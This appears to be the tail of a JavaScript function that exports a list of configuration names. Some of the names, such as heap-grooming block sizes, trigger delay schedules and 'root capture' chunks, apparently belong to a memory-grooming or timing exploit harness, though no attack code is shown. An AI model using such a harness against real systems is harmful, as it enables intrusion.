        SHOT_PLAN_GUARD_DELAYS,
        FRAGMENT_ROLES,
        SPARE_PATH_ROLES,
        PATH_SPARE_SCHEDULE,
        PATH_SPARE_PHASE,
        BENCH_ATTEMPT_LIMIT,
        STOP_ON_DISPLACED_READBACK,
        CONTROL_ATTEMPT,
        WINDOW_MINIMUM_CACHE_HELD,
        FIELD_MINIMUM_CACHE_HELD,
        EXPECTED_COPY_TRIGGER,
        CACHE_FLOOR_SCHEDULE,
        CACHE_FLOOR_CLAMP_LAST,
        WAVE_PHASE_MARKERS,
        TRACE_GROUP_CYCLE,
        MONITORING_ROUNDS,
        CACHE_READ_SIZE,
        WINDOW_SCORE_BYTES,
        WINDOW_SCORE_STRIDE,
        GROOM_FILL_BLOCKS,
        GROOM_BLOCK_SIZE,
        CONTROL_SIZE,
        ROOT_CAPTURE_SIZE,
        ROOT_CAPTURE_BACK,
        ROOT_CAPTURE_GAP,
        ROOT_CAPTURE_CHUNK,
        ROOT_CAPTURE_CHUNKS,
        CACHE_ALIAS_PREFIX,
        roleDelays,
        GUARD_ROLES,
        guardDelays,
        TRIGGER_DELAY_SCHEDULE,
        baselineRoleDelays,
        baselineGuardDelays,
        roleLabels,
        roleShort,
        workerRoles,
        WORKER_COUNT,
        PIN_WORKER_ROLES,
        CANDIDATE_READ_IN_WAVE,
        CANDIDATE_READ_ROLE,
        CANDIDATE_READ_DELAY_NS,
        CANDIDATE_READ_BYTES,
        throughRoles,
        heldRoles,
        overlapRoles,
        OVERLAP_COUNT,
        protectedRoles
    };
}
